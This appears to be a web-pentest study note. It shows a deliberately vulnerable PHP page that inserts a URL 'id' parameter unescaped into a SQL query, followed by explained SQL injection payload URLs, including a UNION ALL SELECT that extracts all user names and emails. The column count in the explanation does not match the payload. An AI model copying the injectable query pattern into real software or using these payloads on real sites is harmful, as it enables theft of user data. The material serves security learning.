# error-based-string4.php

```bash
vim error-based-string4.php
```

```php
<?php

// Include the database connection file
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Error Based String - Without quote</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">
    <?php
    // Check if 'id' parameter is set in the URL
    if (isset($_GET['id'])) {
        // Get the 'id' parameter value directly from user input
        $id = $_GET['id'];

        // Construct SQL query with the 'id' parameter — no quotes around $id
        $query = "SELECT * FROM users WHERE id=($id) LIMIT 0,1";

        // Print the query for debugging or error-based injection
        // echo $query . "<br>";

        // Execute the query
        $result = mysqli_query($connection, $query);

        // If query execution fails, show the database error and stop execution
        if (!$result) {
            die("Database Query Failed: " . print_r(mysqli_error($connection), true));
        }

        // Fetch the resulting user row and display
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo 'Your ID: - ' . $row['id'] . "<br>";
            echo 'Your User Name: - ' . $row['name'];
            echo '</font>';
        }
    }
    ?>
  </font>
</div>

</body>
</html>
```

The URLs you provided demonstrate typical error-based SQL injection payloads used to exploit the vulnerability in `error-based-string4.php` where the `id` parameter is inserted directly without quotes.

## Explanation of the Payloads:

1. **Commenting out the rest of the query to avoid syntax errors:**

```text
http://192.0.2.31/web-pentest/error-based-string4.php?id=2) --+
```

- The `)` closes the opening parenthesis in the SQL statement.
- The `--+` is a SQL comment that comments out the remainder of the SQL query, with the `+` representing a URL-encoded space.
- This payload effectively ends the original query early, useful for testing injection or bypassing.

> Resulting SQL snippet:

```sql
SELECT * FROM users WHERE id=(2) -- <rest is ignored>
```


2. **Union-based data extraction by injecting a UNION ALL SELECT statement:**

```text
http://192.0.2.31/web-pentest/error-based-string4.php?id=2) union all select group_concat(name),group_concat(email),3,4,5 from users --+
```

- The `)` closes the parenthesis in the original query.
- The `union all select` injects a new SELECT clause combining aggregated user names and emails.
- The extra numbers (`3,4,5,6,7`) are filler values to match the expected number of columns.
- The `--+` comments out the rest of the original query.
- `group_concat(name)` and `group_concat(email)` concatenate all names and emails into a single string for display.

> Resulting SQL snippet:

```sql
SELECT * FROM users WHERE id=(2)
UNION ALL SELECT group_concat(name), group_concat(email), 3, 4, 5, 6, 7 FROM users -- <rest ignored>
```

> This retrieves all user names and emails from the `users` table.


### Summary

- `)` is used to close the open parenthesis in the original query.
- `--+` is used to comment out the remainder of the query safely.
- `union all select` is used to union attacker-controlled data to the original query's result.
- `group_concat()` allows aggregation of multiple rows into single output fields for easier reading.

> These URLs are practical examples for exploiting error-based SQL injection vulnerabilities in queries with numeric and parenthesis syntax as in `error-based-string4.php`.

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — payloads for this PoC
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Database-Enumeration]] — enumerate extracted data
- [[Sqlmap]] — automate exploitation
